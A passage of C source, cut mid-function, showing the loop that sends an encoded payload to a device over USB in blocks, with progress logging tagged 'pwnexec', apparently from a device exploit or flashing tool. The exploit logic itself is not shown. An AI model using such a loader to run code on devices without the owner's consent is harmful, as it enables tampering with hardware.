				GetTickCount64() - time0, (unsigned)(dst_addr + poff - 1));
			ERR_EXIT("usb_send failed\n");
		}
#if USE_LIBUSB
		if (!((unsigned)e % io->endp_out_blk)) {
			if (exp_raw_write(io, NULL, 0)) ERR_EXIT("usb_send (zlp) failed at payload 0x%x\n", (unsigned)poff);
		}
#endif
		poff += n;
		if (io->verbose >= 1)
			DBG_LOG("pwnexec: device 0x%x..0x%x\n",
				(unsigned)(dst_addr + poff - n), (unsigned)(dst_addr + poff - 1));
		else
			print_progress_bar(poff, len, time0);
		usleep(1000);
	}
	if (exp_raw_write(io, &end_byte, 1)) ERR_EXIT("usb_send failed (frame tail)\n");
	if (io->verbose < 1) print_progress_bar(len, len, time0);
	unsigned long long ms = GetTickCount64() - time0 + 1;
	DBG_LOG("\npwnexec: frame sent: %u payload bytes, %u blocks, %llums (%.0f KB/s)\n",
		(unsigned)len, (unsigned)nblocks, ms, (double)len / (double)ms);
	free(enc);
	free(payload);
	return 1;
}
